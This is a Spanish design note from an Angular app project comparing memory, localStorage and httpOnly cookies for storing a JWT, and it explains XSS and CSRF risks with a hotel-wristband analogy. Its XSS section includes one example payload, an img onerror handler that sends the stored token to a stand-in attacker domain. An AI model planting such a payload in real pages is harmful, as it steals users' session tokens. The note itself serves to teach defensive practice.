# Dónde guardar el token (JWT) en el front

> Decisión tomada en la tarjeta "Crear login y registro en Angular".
> Código relacionado: `core/services/auth.service.ts` y `shared/utils/jwt.ts`.

---

## Primero: qué es el token, con una analogía

Piensa en la **pulsera de un hotel "todo incluido"**:

| Hotel | Nuestra app |
|---|---|
| En recepción enseñas el DNI y te ponen la pulsera | `POST /auth/login` con email y contraseña → el backend devuelve el JWT |
| En el bar no te piden el DNI otra vez: miran la pulsera | Cada petición lleva `Authorization: Bearer <token>`; el backend no vuelve a mirar la contraseña |
| La pulsera tiene impreso tu nombre y la fecha de salida | El payload del JWT: `sub`, `email`, `displayName`, `roles`, `exp` |
| Tiene un holograma que solo el hotel sabe fabricar | La **firma**, hecha con un secreto que solo tiene el backend |
| El camarero no apunta quién lleva pulsera: le basta con verla | El backend es *stateless*: no guarda una lista de sesiones |
| El día de salida la pulsera deja de valer | `exp`: el token caduca a la hora (`app.jwt.expiration=1h`) |

Dos consecuencias importantes de la analogía:

1. **El front puede LEER la pulsera, pero no comprobar el holograma.** Por eso `jwt.ts` decodifica el payload para mostrar tu nombre, pero quien decide si el token es auténtico es siempre el backend. Si alguien edita a mano el token en el navegador, el front se lo "cree", pero el backend lo rechaza con 401.
2. **Quien tenga la pulsera, entra.** El camarero no sabe si la pulsera es tuya o te la han quitado. Con el JWT pasa igual: si alguien roba el token, puede hacer peticiones como si fuera tú hasta que caduque. **Toda la discusión de este apunte va de eso: dónde guardar la pulsera para que sea difícil robarla.**

### ¿Y el logout? Tirar la pulsera

Como el hotel no lleva una lista de pulseras, "cerrar sesión" es **quitarte la pulsera y tirarla**: `logout()` borra el token del navegador y no llama al backend. Pero ojo: si alguien te la hubiera copiado antes, su copia sigue valiendo hasta `exp`. Por eso los tokens duran poco.

---

## Las tres opciones

### Opción 1 — En memoria (solo la signal)

**Analogía:** llevar la pulsera **en la mano** en vez de en la muñeca. Nadie te la quita sin que lo notes, pero en cuanto sueltas la mano (recargas la página) se cae y tienes que volver a recepción.

```ts
private readonly _token = signal<string | null>(null); // y nada más
```

- ✅ Lo más seguro de las tres frente a scripts maliciosos: el token solo existe dentro de una variable de la app.
- ❌ **Se pierde al recargar (F5), al abrir otra pestaña o al cerrar el navegador.** El usuario tendría que hacer login constantemente.
- Se usa en apps serias, pero **combinada** con un *refresh token* en cookie (ver "Cuándo cambiar" al final), que permite recuperar la sesión al recargar sin pedir la contraseña.

### Opción 2 — `localStorage`  ← la elegida

**Analogía:** dejar la pulsera **en la mesilla de tu habitación**. Cuando vuelves sigue ahí (la sesión sobrevive a recargar y a cerrar el navegador). Pero cualquiera que consiga **entrar en tu habitación** puede cogerla.

```ts
localStorage.setItem('fitness.accessToken', token); // guardar
localStorage.getItem('fitness.accessToken');        // leer (string o null)
localStorage.removeItem('fitness.accessToken');     // borrar
```

`localStorage` es un `Map<String, String>` que el navegador guarda en disco, **uno por web** (origen: protocolo + dominio + puerto). Otra web, como `web-maligna.com`, no puede leer el de `localhost:4200`.

¿Quién es "alguien que entra en tu habitación"? **Cualquier JavaScript que se ejecute DENTRO de tu página.** Eso es un ataque **XSS** (*Cross-Site Scripting*).

#### Ejemplo de XSS

Imagina que el campo "notas" de una sesión de entrenamiento se pintara como HTML sin escapar, y un atacante guardara esta nota:

```html
<img src="x" onerror="fetch('https://web-maligna.com/robar?t=' + localStorage.getItem('fitness.accessToken'))">
```

Cuando abrieras esa sesión, el navegador intentaría cargar la imagen `x`, fallaría, ejecutaría el `onerror` y **enviaría tu token al atacante**. Con él podría usar la API como tú durante una hora.

#### Por qué en Angular es difícil que pase

Angular **escapa por defecto** todo lo que pintas con `{{ }}`. Esa nota se vería en pantalla como texto literal (`<img src="x" ...>`), sin ejecutarse nunca. Es como si el recepcionista leyera en voz alta la nota sospechosa en vez de obedecerla.

El riesgo vuelve si te saltas esa protección:

| Peligroso | Por qué |
|---|---|
| `[innerHTML]="contenidoDelUsuario"` | Pinta HTML. Angular lo sanea (quita `onerror`, `<script>`...), pero es la puerta que más se suele abrir por error |
| `bypassSecurityTrustHtml(...)` y familia | Le dices a Angular "confía en mí, no sanees". Con datos del usuario: nunca |
| Scripts de terceros (analíticas, widgets, una dependencia de npm comprometida) | Se ejecutan dentro de tu página con los mismos permisos que tu código: pueden leer `localStorage` |

### Opción 3 — Cookie `httpOnly`

**Analogía:** la **caja fuerte de la habitación que solo puede abrir recepción**. Tú no puedes sacar la pulsera, ni tampoco un ladrón que entre, pero cada vez que vas al bar el hotel la enseña automáticamente por ti.

- El backend envía el token con `Set-Cookie: token=...; HttpOnly; Secure; SameSite=Strict`.
- `HttpOnly` = **JavaScript no puede leerla** (`document.cookie` no la ve). Un XSS ya no puede *robar* el token.
- El navegador **la adjunta sola** en cada petición a ese backend. El front ni la toca.

Parece perfecta, pero tiene dos costes:

**1. Reabre la puerta al CSRF** (*Cross-Site Request Forgery*). Como el navegador adjunta la cookie **solo**, también lo hace cuando la petición la provoca **otra web**.

> **Analogía:** recibes una carta de "web-maligna.com" que dice "lleve este sobre al bar del hotel". Tú (el navegador) lo llevas, y el bar ve tu pulsera en la caja fuerte y obedece lo que pone dentro: "borrar todos sus programas".

Hoy el backend tiene CSRF desactivado (`SecurityConfig`) precisamente porque no usa cookies: con `Authorization: Bearer`, el token solo viaja si **nuestro código** lo añade, y una web externa no puede hacerlo. Con cookies habría que volver a activarlo (`SameSite`, tokens CSRF...).

**2. Obliga a cambiar el backend y la configuración:** que el login emita la cookie, leer el token de la cookie en vez de la cabecera, un endpoint de logout que la borre (el JS no puede), CORS con `allowCredentials`, y `withCredentials: true` en las peticiones de Angular.

Además, **no elimina el XSS del todo**: un script malicioso ya no puede *llevarse* la pulsera, pero sí puede hacer peticiones *desde tu página* mientras la tienes abierta (el navegador adjuntará la cookie igualmente). Limita el daño, no lo hace imposible.

---

## Comparación

| | Memoria | `localStorage` | Cookie `httpOnly` |
|---|---|---|---|
| ¿Sobrevive a recargar? | ❌ | ✅ | ✅ |
| ¿Un XSS puede **robar** el token? | Difícil | ✅ Sí | ❌ No |
| ¿Riesgo de CSRF? | ❌ | ❌ | ✅ Hay que protegerse |
| ¿Cambios en el backend? | Ninguno | Ninguno | Bastantes |
| ¿Quién envía el token? | Nuestro interceptor | Nuestro interceptor | El navegador, solo |
| Analogía | Pulsera en la mano | Pulsera en la mesilla | Caja fuerte que abre recepción |

> `sessionStorage` es una variante de `localStorage` que se borra al cerrar la **pestaña**. Mismo riesgo de XSS y menos comodidad (cada pestaña nueva pide login): no aporta mucho aquí.

---

## La decisión: `localStorage` + tokens cortos + escapado de Angular

**Por qué:**
- Es un proyecto de aprendizaje con un backend *stateless* que ya funciona con `Authorization: Bearer`. La cookie obligaría a rehacer media seguridad del backend (CSRF, CORS, logout en servidor) para ganar poco a esta escala.
- La sesión sobrevive a recargar, que es lo que espera cualquier usuario.
- El riesgo principal (XSS) está **mitigado** por cómo trabaja Angular y por cómo usamos el token.

**Cómo se mitiga el riesgo:**

| Medida | Qué protege |
|---|---|
| Angular escapa `{{ }}` y sanea `[innerHTML]` | Que se ejecute un script inyectado (la "entrada a la habitación") |
| Token de **1 hora** | Si aun así lo roban, la pulsera robada caduca pronto |
| El payload no lleva nada sensible (ni contraseña ni datos privados) | Leerlo no da más información que la que ya ve el usuario |
| `readStoredToken()` descarta tokens caducados al arrancar | No se restaura una sesión "muerta" ni se envía un token inútil |
| `saveToken()`/`clearToken()` escriben signal y `localStorage` a la vez | Que el estado de la app y lo guardado no se desincronicen |

**Reglas para que la decisión siga siendo segura** (cosas a NO hacer en este proyecto):
- No usar `bypassSecurityTrust*` con contenido que venga del usuario o del backend.
- Evitar `[innerHTML]`; si hace falta, que sea con contenido controlado por nosotros.
- No hacer `console.log` del token ni mandarlo a herramientas de analítica o errores.
- No guardar en `localStorage` nada más sensible que el token.
- Revisar con cariño las dependencias nuevas (Dependabot ayuda): un paquete comprometido corre dentro de la página.

---

## Cómo lo hace el código

```ts
// auth.service.ts
const TOKEN_KEY = 'fitness.accessToken';

// Al arrancar: lo que haya en localStorage (si no ha caducado) → signal
private readonly _token = signal<string | null>(readStoredToken());

private saveToken(token: string): void {   // login
  localStorage.setItem(TOKEN_KEY, token);
  this._token.set(token);
}

private clearToken(): void {               // logout
  localStorage.removeItem(TOKEN_KEY);
  this._token.set(null);
}
```

- `localStorage` es la **mesilla**: solo se lee una vez, al arrancar la app.
- La **signal** es la pulsera puesta: es lo que lee la app (navbar, interceptor) y lo que la hace reaccionar. `localStorage` no avisa a Angular cuando cambia; la signal sí.

Para verlo: DevTools → *Application* → *Local Storage* → `http://localhost:4200` → clave `fitness.accessToken`. Si copias el valor en [jwt.io](https://jwt.io) verás el payload: es la prueba de que va **firmado pero no cifrado**. Lo de jwt.io hazlo solo con tokens de desarrollo: pegar ahí un token real es como enseñarle tu pulsera a un desconocido.

---

## Cuándo cambiar de opción

Si el proyecto creciera (usuarios reales, sesiones largas), el patrón habitual combina las dos opciones seguras:

- **Access token corto (5–15 min) en memoria**: lo que se envía en cada petición.
- **Refresh token largo en cookie `httpOnly`**: solo sirve para pedir un access token nuevo (`POST /auth/refresh`) al recargar o cuando caduca.

**Analogía:** la pulsera del día la llevas en la mano (si la pierdes, poco daño: dura unos minutos), y la **tarjeta de la habitación** está en la caja fuerte. Con ella recepción te da una pulsera nueva cuando la necesitas.

Exige endpoints nuevos en el backend, rotación de refresh tokens y protección CSRF solo para `/auth/refresh`. Es una buena tarjeta futura, no algo necesario ahora.

---

## Para investigar

- OWASP Cheat Sheet **"HTML5 Security"** → apartado *Local Storage*.
- OWASP Cheat Sheet **"Cross-Site Request Forgery Prevention"**.
- angular.dev → **Best practices → Security** (cómo escapa y sanea Angular, y qué hace `bypassSecurityTrust*`).
- MDN → **`Set-Cookie`** (atributos `HttpOnly`, `Secure`, `SameSite`).
